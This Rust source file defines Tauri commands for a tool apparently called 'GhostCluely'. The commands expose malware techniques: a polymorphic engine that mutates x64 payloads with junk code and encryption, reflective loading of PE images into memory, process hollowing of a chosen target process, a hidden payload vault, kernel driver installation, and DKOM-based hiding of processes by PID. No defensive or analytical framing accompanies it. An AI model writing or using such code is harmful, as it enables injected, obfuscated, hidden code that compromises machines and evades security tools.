use crate::ghost::{injector, kernel, loader, poly, vault};
use serde::Serialize;
use std::path::Path;
use std::sync::{Mutex, OnceLock};
use std::time::{SystemTime, UNIX_EPOCH};

fn time_seed() -> u64 {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_nanos() as u64)
        .unwrap_or(0x9E37_79B9_7F4A_7C15);
    let mixed = nanos ^ (u64::from(std::process::id()) << 32);
    if mixed == 0 {
        0x9E37_79B9_7F4A_7C15
    } else {
        mixed
    }
}

fn parse_seed(input: Option<String>) -> Result<u64, String> {
    match input {
        None => Ok(time_seed()),
        Some(raw) => {
            let trimmed = raw.trim();
            if trimmed.is_empty() {
                return Ok(time_seed());
            }
            let parsed = if let Some(hex) = trimmed
                .strip_prefix("0x")
                .or_else(|| trimmed.strip_prefix("0X"))
            {
                u64::from_str_radix(hex, 16)
            } else {
                trimmed.parse::<u64>()
            };
            parsed.map_err(|e| format!("invalid seed `{trimmed}`: {e}"))
        }
    }
}

fn hex_u64(value: u64) -> String {
    format!("0x{value:x}")
}

fn hex_usize(value: usize) -> String {
    format!("0x{value:x}")
}

fn decode_input(encoded: &str, label: &str) -> Result<Vec<u8>, String> {
    vault::decode_blob(encoded).map_err(|err| format!("{label}: {err}"))
}

fn loaded_modules() -> &'static Mutex<Vec<loader::LoadedModule>> {
    static LOADED: OnceLock<Mutex<Vec<loader::LoadedModule>>> = OnceLock::new();
    LOADED.get_or_init(|| Mutex::new(Vec::new()))
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostStatusDto {
    pub platform: String,
    pub reflective_loader: bool,
    pub process_hollowing: bool,
    pub kernel_driver: bool,
    pub polymorphic_engine: bool,
    pub vault_backend: String,
    pub summary: String,
}

#[tauri::command]
pub fn ghost_status() -> GhostStatusDto {
    let is_windows = cfg!(target_os = "windows");
    let platform = std::env::consts::OS.to_string();
    GhostStatusDto {
        platform: platform.clone(),
        reflective_loader: is_windows,
        process_hollowing: is_windows,
        kernel_driver: is_windows,
        polymorphic_engine: true,
        vault_backend: vault::backend_name().to_string(),
        summary: if is_windows {
            "GhostCluely OS stack ready: reflective loader, process hollowing, DKOM driver control and x64 polymorphic engine".to_string()
        } else {
            format!(
                "GhostCluely x64 polymorphic engine and payload vault active; reflective loading, process hollowing and the DKOM driver require Windows (host: {platform})"
            )
        },
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostMutateDto {
    pub blob_b64: String,
    pub blob_len: usize,
    pub plain_len: usize,
    pub stub_len: usize,
    pub seed: String,
    pub encryption_seed: String,
    pub registers: Vec<String>,
}

#[tauri::command]
pub fn ghost_mutate_x64(
    payload_b64: String,
    seed: Option<String>,
    junk_density: Option<u8>,
) -> Result<GhostMutateDto, String> {
    let payload = decode_input(&payload_b64, "payload")?;
    let seed = parse_seed(seed)?;
    let config = poly::MutationConfig {
        seed,
        junk_density: junk_density.unwrap_or(2),
    };
    let result = poly::polymorph_x64(&payload, &config).map_err(|e| e.to_string())?;
    Ok(GhostMutateDto {
        blob_b64: vault::encode_blob(&result.blob),
        blob_len: result.blob.len(),
        plain_len: result.plain_len,
        stub_len: result.stub_len,
        seed: hex_u64(result.seed),
        encryption_seed: hex_u64(result.encryption_seed),
        registers: result
            .registers
            .names()
            .iter()
            .map(|name| (*name).to_string())
            .collect(),
    })
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostMapPlanDto {
    pub is_pe32_plus: bool,
    pub image_base: String,
    pub image_size: u32,
    pub entry_rva: u32,
    pub section_count: usize,
    pub relocation_count: usize,
    pub import_library_count: usize,
    pub import_symbol_count: usize,
}

#[tauri::command]
pub fn ghost_plan_map(pe_b64: String) -> Result<GhostMapPlanDto, String> {
    let bytes = decode_input(&pe_b64, "pe image")?;
    let plan = loader::plan_map(&bytes).map_err(|e| e.to_string())?;
    Ok(GhostMapPlanDto {
        is_pe32_plus: plan.is_pe32_plus,
        image_base: hex_u64(plan.image_base),
        image_size: plan.image_size,
        entry_rva: plan.entry_rva,
        section_count: plan.section_count,
        relocation_count: plan.relocation_count,
        import_library_count: plan.import_library_count,
        import_symbol_count: plan.import_symbol_count,
    })
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostLoadedModuleDto {
    pub base: String,
    pub entry: String,
    pub size: usize,
}

#[tauri::command]
pub fn ghost_reflective_load(pe_b64: String) -> Result<GhostLoadedModuleDto, String> {
    let bytes = decode_input(&pe_b64, "pe image")?;
    let module = loader::reflective_load(&bytes).map_err(|e| e.to_string())?;
    let dto = GhostLoadedModuleDto {
        base: hex_usize(module.base),
        entry: hex_usize(module.entry),
        size: module.size,
    };
    let mut list = loaded_modules()
        .lock()
        .map_err(|_| "loaded module list lock poisoned".to_string())?;
    list.push(module);
    Ok(dto)
}

#[tauri::command]
pub fn ghost_unload_modules() -> Result<(), String> {
    let modules: Vec<loader::LoadedModule> = {
        let mut list = loaded_modules()
            .lock()
            .map_err(|_| "loaded module list lock poisoned".to_string())?;
        std::mem::take(&mut *list)
    };
    let mut errors = Vec::new();
    for module in modules.iter().rev() {
        if let Err(err) = loader::unload_module(module) {
            errors.push(err.to_string());
        }
    }
    if errors.is_empty() {
        Ok(())
    } else {
        Err(errors.join("; "))
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostVaultStoreDto {
    pub location: String,
    pub blob_len: usize,
}

#[tauri::command]
pub fn ghost_vault_store(name: String, blob_b64: String) -> Result<GhostVaultStoreDto, String> {
    let bytes = decode_input(&blob_b64, "vault blob")?;
    let location = vault::store_blob(&name, &bytes).map_err(|e| e.to_string())?;
    Ok(GhostVaultStoreDto {
        location,
        blob_len: bytes.len(),
    })
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostPayloadDto {
    pub blob_b64: String,
    pub blob_len: usize,
}

#[tauri::command]
pub fn ghost_vault_load(name: String) -> Result<GhostPayloadDto, String> {
    let bytes = vault::load_blob(&name).map_err(|e| e.to_string())?;
    Ok(GhostPayloadDto {
        blob_b64: vault::encode_blob(&bytes),
        blob_len: bytes.len(),
    })
}

#[tauri::command]
pub fn ghost_vault_delete(name: String) -> Result<(), String> {
    vault::delete_blob(&name).map_err(|e| e.to_string())
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostHostProcessDto {
    pub pid: u32,
    pub name: String,
}

#[tauri::command]
pub fn ghost_list_host_processes() -> Result<Vec<GhostHostProcessDto>, String> {
    let hosts = injector::list_host_processes().map_err(|e| e.to_string())?;
    Ok(hosts
        .into_iter()
        .map(|process| GhostHostProcessDto {
            pid: process.pid,
            name: process.name,
        })
        .collect())
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostHollowReportDto {
    pub pid: u32,
    pub tid: u32,
    pub target: String,
    pub base: String,
    pub entry: String,
    pub image_size: usize,
}

#[tauri::command]
pub fn ghost_hollow_process(
    payload_b64: String,
    target_process: Option<String>,
) -> Result<GhostHollowReportDto, String> {
    let payload = decode_input(&payload_b64, "payload")?;
    let report =
        injector::hollow_process(&payload, target_process.as_deref()).map_err(|e| e.to_string())?;
    Ok(GhostHollowReportDto {
        pid: report.pid,
        tid: report.tid,
        target: report.target,
        base: hex_usize(report.base),
        entry: hex_usize(report.entry),
        image_size: report.image_size,
    })
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GhostDriverStatusDto {
    pub supported: bool,
    pub installed: bool,
    pub running: bool,
    pub device_present: bool,
    pub detail: String,
}

impl From<kernel::DriverStatus> for GhostDriverStatusDto {
    fn from(value: kernel::DriverStatus) -> Self {
        Self {
            supported: value.supported,
            installed: value.installed,
            running: value.running,
            device_present: value.device_present,
            detail: value.detail,
        }
    }
}

#[tauri::command]
pub fn ghost_kernel_status() -> GhostDriverStatusDto {
    kernel::driver_status().into()
}

#[tauri::command]
pub fn ghost_kernel_install(driver_path: String) -> Result<GhostDriverStatusDto, String> {
    kernel::install_driver(Path::new(&driver_path))
        .map(Into::into)
        .map_err(|e| e.to_string())
}

#[tauri::command]
pub fn ghost_kernel_start() -> Result<GhostDriverStatusDto, String> {
    kernel::start_driver()
        .map(Into::into)
        .map_err(|e| e.to_string())
}

#[tauri::command]
pub fn ghost_kernel_stop() -> Result<GhostDriverStatusDto, String> {
    kernel::stop_driver()
        .map(Into::into)
        .map_err(|e| e.to_string())
}

#[tauri::command]
pub fn ghost_kernel_uninstall() -> Result<GhostDriverStatusDto, String> {
    kernel::uninstall_driver()
        .map(Into::into)
        .map_err(|e| e.to_string())
}

#[tauri::command]
pub fn ghost_kernel_hide_process(pid: u32) -> Result<(), String> {
    kernel::hide_process(pid).map_err(|e| e.to_string())
}
